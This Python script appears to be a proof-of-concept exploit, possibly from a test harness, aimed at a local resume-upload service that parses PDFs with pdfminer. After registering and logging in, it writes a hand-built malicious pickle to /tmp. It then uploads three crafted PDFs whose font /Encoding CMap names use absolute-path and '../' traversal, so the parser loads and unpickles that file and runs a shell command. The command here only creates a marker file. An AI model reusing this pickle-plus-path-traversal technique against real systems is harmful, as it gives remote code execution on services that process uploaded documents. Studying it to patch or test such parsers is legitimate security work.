import sys
import os
import gzip
import pickle
import struct
import time
import urllib.request
import urllib.parse
import http.cookiejar

BENIGN = '--benign' in sys.argv

HOST = 'http://127.0.0.1:8000'

# Wait for server
for i in range(30):
    try:
        urllib.request.urlopen(HOST + '/', timeout=2)
        break
    except Exception:
        time.sleep(0.5)

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def do_request(url, data=None, content_type=None, method='GET'):
    if data is not None:
        req = urllib.request.Request(url, data=data, method='POST')
    else:
        req = urllib.request.Request(url, method=method)
    if content_type:
        req.add_header('Content-Type', content_type)
    try:
        resp = opener.open(req, timeout=10)
        body = resp.read()
        return resp.status, body
    except urllib.error.HTTPError as e:
        return e.code, e.read()

def form_encode(fields):
    return urllib.parse.urlencode(fields).encode('utf-8')

# Register
do_request(HOST + '/register', form_encode({
    'username': 'testuser',
    'email': 'test@test.com',
    'password': 'password123'
}), 'application/x-www-form-urlencoded')

# Login
do_request(HOST + '/login', form_encode({
    'email': 'test@test.com',
    'password': 'password123'
}), 'application/x-www-form-urlencoded')

if BENIGN:
    # Create a simple valid PDF
    pdf_content = b"""%PDF-1.4
1 0 obj
<< /Type /Catalog /Pages 2 0 R >>
endobj
2 0 obj
<< /Type /Pages /Kids [3 0 R] /Count 1 >>
endobj
3 0 obj
<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792]
   /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>
endobj
4 0 obj
<< /Length 44 >>
stream
BT /F1 12 Tf 100 700 Td (Hello World) Tj ET
endstream
endobj
5 0 obj
<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>
endobj
xref
0 6
0000000000 65535 f 
0000000009 00000 n 
0000000058 00000 n 
0000000115 00000 n 
0000000266 00000 n 
0000000360 00000 n 
trailer
<< /Size 6 /Root 1 0 R >>
startxref
434
%%EOF"""
    boundary = b'----WebKitFormBoundary7MA4YWxkTrZu0gW'
    body = b'--' + boundary + b'\r\n'
    body += b'Content-Disposition: form-data; name="resume"; filename="test.pdf"\r\n'
    body += b'Content-Type: application/pdf\r\n\r\n'
    body += pdf_content + b'\r\n'
    body += b'--' + boundary + b'--\r\n'
    ct = 'multipart/form-data; boundary=' + boundary.decode()
    status, resp_body = do_request(HOST + '/predict', body, ct)
    print(f'{status} {resp_body[:200]}')
    sys.exit(0)

# === EXPLOIT MODE ===

# Step 1: Create malicious pickle
PICKLE_DIR = '/tmp'
PICKLE_NAME = 'pwned'
PICKLE_PATH = os.path.join(PICKLE_DIR, PICKLE_NAME + '.pickle.gz')

class Exploit:
    def __reduce__(self):
        import os
        return (os.system, ('touch /tmp/vexds_watch/pwned',))

# We need to write pickle that when deserialized runs the command
# But we can't use os.system in reduce directly in this script context
# Let's manually craft the pickle bytes
import io
import pickletools

# Craft pickle payload manually
payload_code = b"import os; os.makedirs('/tmp/vexds_watch', exist_ok=True); open('/tmp/vexds_watch/pwned','w').close()"

# Use pickle protocol to call exec()
# cos\nsystem\n(S'touch /tmp/vexds_watch/pwned'\ntR.
pickle_payload = b"cos\nsystem\n(S'touch /tmp/vexds_watch/pwned'\ntR."

with gzip.open(PICKLE_PATH, 'wb') as f:
    f.write(pickle_payload)

# Step 2: Figure out the traversal path
# _load_data tries:
#   1. os.path.join("/usr/share/pdfminer/", name + ".pickle.gz")
#   2. os.path.join(<pdfminer_cmap_dir>, name + ".pickle.gz")
# We need name such that os.path.join(directory, name + ".pickle.gz") == PICKLE_PATH
# name + ".pickle.gz" must equal an absolute path or relative traversal
# If name starts with "/", os.path.join(dir, "/tmp/pwned.pickle.gz") = "/tmp/pwned.pickle.gz"... 
# Wait no. os.path.join behavior: if second arg is absolute, it replaces.
# But filename = "%s.pickle.gz" % name, so if name = "/tmp/pwned", filename = "/tmp/pwned.pickle.gz"
# os.path.join(dir, "/tmp/pwned.pickle.gz") = "/tmp/pwned.pickle.gz" !
# But does pdfminer strip slashes? It only does name.replace("\0", "")
# So the CMap name in the PDF should be "/tmp/pwned"

# But actually the name comes from the PDF's font encoding CMap name.
# In PDF, when a font has /Encoding /CMapName, pdfminer tries to load it.
# Actually, the CMap is specified in /ToUnicode or /Encoding for CIDFont.

# Let me look at how CMap names flow. In pdfminer, for Type0 fonts:
# The /Encoding value in a Type0 font dict specifies the CMap name.
# CMapDB.get_cmap(name) calls _load_data(name)

# So I need a Type0 font with /Encoding set to our traversal name.

cmap_name = b'/tmp/pwned'

# Build a minimal PDF with a Type0 font referencing our CMap
def build_exploit_pdf():
    objects = {}
    
    # We need:
    # 1. Catalog -> Pages
    # 2. Pages -> Page
    # 3. Page with content stream that uses the font
    # 4. Font (Type0) with /Encoding pointing to our cmap name
    # 5. A descendant CIDFont
    
    # CIDSystemInfo
    cidsysinfo = b'<< /Registry (Adobe) /Ordering (Identity) /Supplement 0 >>'
    
    # DescendantFont (CIDFont)
    # obj 7: CIDFont
    obj7 = b'7 0 obj\n<< /Type /Font /Subtype /CIDFontType2 /BaseFont /Arial /CIDSystemInfo ' + cidsysinfo + b' /W [] /DW 1000 /FontDescriptor 8 0 R >>\nendobj'
    
    # FontDescriptor
    obj8 = b'8 0 obj\n<< /Type /FontDescriptor /FontName /Arial /Flags 32 /ItalicAngle 0 /Ascent 905 /Descent -212 /CapHeight 716 /StemV 80 >>\nendobj'
    
    # Type0 Font with our malicious encoding
    obj5 = b'5 0 obj\n<< /Type /Font /Subtype /Type0 /BaseFont /Arial /Encoding ' + cmap_name + b' /DescendantFonts [7 0 R] >>\nendobj'
    
    # Content stream - just show some text
    stream_content = b'BT /F1 12 Tf 100 700 Td (Test Resume Content) Tj ET'
    obj4 = b'4 0 obj\n<< /Length ' + str(len(stream_content)).encode() + b' >>\nstream\n' + stream_content + b'\nendstream\nendobj'
    
    # Page
    obj3 = b'3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>\nendobj'
    
    # Pages
    obj2 = b'2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj'
    
    # Catalog
    obj1 = b'1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj'
    
    all_objs = [obj1, obj2, obj3, obj4, obj5, obj7, obj8]
    
    pdf = b'%PDF-1.4\n'
    offsets = {}
    obj_nums = [1, 2, 3, 4, 5, 7, 8]
    
    for obj_data, obj_num in zip(all_objs, obj_nums):
        offsets[obj_num] = len(pdf)
        pdf += obj_data + b'\n'
    
    xref_offset = len(pdf)
    pdf += b'xref\n'
    max_obj = max(obj_nums) + 1
    pdf += b'0 ' + str(max_obj).encode() + b'\n'
    pdf += b'0000000000 65535 f \n'
    for i in range(1, max_obj):
        if i in offsets:
            pdf += (b'%010d 00000 n \n' % offsets[i])
        else:
            pdf += b'0000000000 00000 f \n'
    
    pdf += b'trailer\n'
    pdf += b'<< /Size ' + str(max_obj).encode() + b' /Root 1 0 R >>\n'
    pdf += b'startxref\n'
    pdf += str(xref_offset).encode() + b'\n'
    pdf += b'%%EOF\n'
    
    return pdf

pdf_data = build_exploit_pdf()

# Upload PDF
boundary = b'----WebKitFormBoundaryExploit'
body = b'--' + boundary + b'\r\n'
body += b'Content-Disposition: form-data; name="resume"; filename="exploit.pdf"\r\n'
body += b'Content-Type: application/pdf\r\n\r\n'
body += pdf_data + b'\r\n'
body += b'--' + boundary + b'--\r\n'
ct = 'multipart/form-data; boundary=' + boundary.decode()

status, resp_body = do_request(HOST + '/predict', body, ct)
print(f'Response: {status}')

# The /Encoding name might need to be a PDF name object.
# In PDF, /Encoding /SomeName means SomeName is a name.
# But for CMap, it could also be a name like /Identity-H
# pdfminer resolves font encoding - let's also try with the name as a string
# Actually in PDF syntax, /tmp/pwned would be parsed as the name "tmp" followed by /pwned
# We need to use a PDF name with special encoding or a string.
# PDF names: slash characters need to be encoded as #2F
# So /tmp/pwned as a name would be /#2Ftmp#2Fpwned

# Let me try another approach: use a parenthesized string for encoding
# Actually, for Type0 fonts, Encoding can be a name or a stream (CMap stream)
# Let's try with the name properly encoded

def build_exploit_pdf_v2():
    # Encode the CMap name as a PDF name: /tmp/pwned -> need #2F for /
    # Actually the PDF name token starts with / so: /#2Ftmp#2Fpwned
    # This would decode to the name /tmp/pwned
    
    encoded_name = b'/#2Ftmp#2Fpwned'
    
    stream_content = b'BT /F1 12 Tf 100 700 Td (Test Resume) Tj ET'
    
    parts = []
    parts.append(b'%PDF-1.4')
    
    obj_data = []
    # obj 1: Catalog
    obj_data.append((1, b'<< /Type /Catalog /Pages 2 0 R >>'))
    # obj 2: Pages
    obj_data.append((2, b'<< /Type /Pages /Kids [3 0 R] /Count 1 >>'))
    # obj 3: Page
    obj_data.append((3, b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>'))
    # obj 4: Content stream
    obj_data.append((4, b'<< /Length ' + str(len(stream_content)).encode() + b' >>\nstream\n' + stream_content + b'\nendstream'))
    # obj 5: Type0 Font
    obj_data.append((5, b'<< /Type /Font /Subtype /Type0 /BaseFont /Arial /Encoding ' + encoded_name + b' /DescendantFonts [7 0 R] >>'))
    # obj 7: CIDFont
    obj_data.append((7, b'<< /Type /Font /Subtype /CIDFontType2 /BaseFont /Arial /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> /DW 1000 /FontDescriptor 8 0 R >>'))
    # obj 8: FontDescriptor
    obj_data.append((8, b'<< /Type /FontDescriptor /FontName /Arial /Flags 32 /ItalicAngle 0 /Ascent 905 /Descent -212 /CapHeight 716 /StemV 80 >>'))
    
    pdf = b'%PDF-1.4\n'
    offsets = {}
    
    for num, data in obj_data:
        offsets[num] = len(pdf)
        pdf += str(num).encode() + b' 0 obj\n' + data + b'\nendobj\n'
    
    xref_offset = len(pdf)
    max_obj = max(offsets.keys()) + 1
    pdf += b'xref\n0 ' + str(max_obj).encode() + b'\n'
    pdf += b'0000000000 65535 f \n'
    for i in range(1, max_obj):
        if i in offsets:
            pdf += b'%010d 00000 n \n' % offsets[i]
        else:
            pdf += b'0000000000 00000 f \n'
    
    pdf += b'trailer\n<< /Size ' + str(max_obj).encode() + b' /Root 1 0 R >>\nstartxref\n' + str(xref_offset).encode() + b'\n%%EOF\n'
    return pdf

pdf_data2 = build_exploit_pdf_v2()
body2 = b'--' + boundary + b'\r\n'
body2 += b'Content-Disposition: form-data; name="resume"; filename="exploit2.pdf"\r\n'
body2 += b'Content-Type: application/pdf\r\n\r\n'
body2 += pdf_data2 + b'\r\n'
body2 += b'--' + boundary + b'--\r\n'

status2, resp_body2 = do_request(HOST + '/predict', body2, ct)
print(f'Response v2: {status2}')

# Also try with relative path traversal from the cmap directory
# pdfminer's cmap dir is something like /usr/lib/python3/site-packages/pdfminer/cmap/
# We need to traverse up to /tmp/
# ../../../../../../../tmp/pwned
def build_exploit_pdf_v3():
    # Use a name with many ../ to traverse to /tmp/pwned
    # In PDF name encoding, . is literal, / is #2F
    traversal = b'..#2F' * 10 + b'tmp#2Fpwned'
    encoded_name = b'/' + traversal
    
    stream_content = b'BT /F1 12 Tf 100 700 Td (Test Resume) Tj ET'
    
    obj_data = []
    obj_data.append((1, b'<< /Type /Catalog /Pages 2 0 R >>'))
    obj_data.append((2, b'<< /Type /Pages /Kids [3 0 R] /Count 1 >>'))
    obj_data.append((3, b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>'))
    obj_data.append((4, b'<< /Length ' + str(len(stream_content)).encode() + b' >>\nstream\n' + stream_content + b'\nendstream'))
    obj_data.append((5, b'<< /Type /Font /Subtype /Type0 /BaseFont /Arial /Encoding ' + encoded_name + b' /DescendantFonts [7 0 R] >>'))
    obj_data.append((7, b'<< /Type /Font /Subtype /CIDFontType2 /BaseFont /Arial /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> /DW 1000 /FontDescriptor 8 0 R >>'))
    obj_data.append((8, b'<< /Type /FontDescriptor /FontName /Arial /Flags 32 /ItalicAngle 0 /Ascent 905 /Descent -212 /CapHeight 716 /StemV 80 >>'))
    
    pdf = b'%PDF-1.4\n'
    offsets = {}
    for num, data in obj_data:
        offsets[num] = len(pdf)
        pdf += str(num).encode() + b' 0 obj\n' + data + b'\nendobj\n'
    
    xref_offset = len(pdf)
    max_obj = max(offsets.keys()) + 1
    pdf += b'xref\n0 ' + str(max_obj).encode() + b'\n'
    pdf += b'0000000000 65535 f \n'
    for i in range(1, max_obj):
        if i in offsets:
            pdf += b'%010d 00000 n \n' % offsets[i]
        else:
            pdf += b'0000000000 00000 f \n'
    pdf += b'trailer\n<< /Size ' + str(max_obj).encode() + b' /Root 1 0 R >>\nstartxref\n' + str(xref_offset).encode() + b'\n%%EOF\n'
    return pdf

pdf_data3 = build_exploit_pdf_v3()
body3 = b'--' + boundary + b'\r\n'
body3 += b'Content-Disposition: form-data; name="resume"; filename="exploit3.pdf"\r\n'
body3 += b'Content-Type: application/pdf\r\n\r\n'
body3 += pdf_data3 + b'\r\n'
body3 += b'--' + boundary + b'--\r\n'

status3, resp_body3 = do_request(HOST + '/predict', body3, ct)
print(f'Response v3: {status3}')
print('Done')
